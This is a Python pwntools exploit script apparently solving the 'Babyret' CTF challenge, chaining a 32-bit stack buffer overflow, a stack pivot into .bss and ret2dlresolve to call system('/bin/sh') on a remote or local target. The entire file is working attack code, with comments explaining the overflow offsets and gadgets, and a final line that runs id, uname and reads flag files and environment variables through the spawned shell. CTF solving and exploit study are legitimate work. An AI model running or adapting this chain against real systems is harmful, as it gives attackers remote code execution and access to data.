#!/usr/bin/env python3
# Babyret (BUUCTF) — 32-bit stack overflow -> stack pivot + ret2dlresolve -> system("/bin/sh")
#
# Binary: i386, PIE off (base 0x8048000), NX on, Partial RELRO, no canary, stripped.
#
# Vulnerability (sub_804845B):
#   char buf[?] @ [ebp-0x2a]; read(0, buf, 0x40)  -> 64 bytes into a 42-byte buffer
#   -> 22-byte overflow: saved ebp @ +42, return address @ +46.
#   After read, scanf("%s", 0x804A060) writes an UNLIMITED string into .bss.
#
# Imported functions: read, scanf, __libc_start_main, __gmon_start__  (NO puts/write/printf)
#   -> no libc leak possible -> ret2dlresolve (libc-version independent, works on remote 2.23 too).
#
# Key gotcha: the dynamic resolver (_dl_fixup) needs writable stack BELOW the ROP chain.
#   .bss near 0x804a060 is too close to the RELRO boundary (0x804a000, read-only) and the
#   resolver segfaults when it pushes past it. So we pivot the stack up to 0x804a900 first.
#
# Gadgets: leave;ret = 0x804848b ; plt0 = 0x8048310

from pwn import *

HOST = "CHANGE_ME"
PORT = 9997

context(arch='i386', os='linux')

elf = ELF('./pwn')

LEAVE_RET   = 0x804848b   # leave ; ret
PLT0        = 0x8048310   # .plt[0] dynamic resolver stub
SCANF_BSS   = 0x804A060   # scanf("%s", 0x804A060) target (fixed)
PIVOT       = 0x804A900   # stack pivot target (high .bss; leaves resolver stack room)
DL_DATA     = 0x804A940   # ret2dlresolve payload location

# --- stage 1: overflow -> pivot stack straight to PIVOT ---
stage1 = b'A'*42 + p32(PIVOT) + p32(LEAVE_RET) + b'B'*14   # 64 bytes

# --- stage 2: scanf string -> whitespace-free chain + dlresolve payload ---
dl = Ret2dlresolvePayload(elf, symbol='system', args=['/bin/sh'], data_addr=DL_DATA)
binsh = dl.data_addr + dl.payload.index(b'/bin/sh')

chain  = p32(0)               # dummy ebp (popped by leave;ret)
chain += p32(PLT0)            # resolver stub
chain += p32(dl.reloc_index)  # fake relocation index
chain += p32(0xdeadbeef)      # system()'s return address
chain += p32(binsh)           # arg: "/bin/sh"

stage2  = b'A' * (PIVOT - SCANF_BSS)
stage2 += chain
stage2 += b'A' * (DL_DATA - PIVOT - len(chain))
stage2 += dl.payload

assert all(b not in b' \t\n\v\f\r' for b in stage2), "stage2 contains scanf whitespace"

log.info("dl.reloc_index = %#x", dl.reloc_index)
log.info("binsh          = %#x", binsh)

def go(r):
    r.send(stage1)
    sleep(0.1)
    r.sendline(stage2)          # triggers pivot -> dlresolve -> system("/bin/sh")
    sleep(0.3)
    r.sendline(b'id; uname -a; cat /flag* /home/*/flag* 2>/dev/null; env | grep -i flag')

if __name__ == '__main__':
    if HOST == "CHANGE_ME":
        io = process('./pwn')
    else:
        io = remote(HOST, PORT, ssl=True, sni=HOST)
    go(io)
    io.interactive()
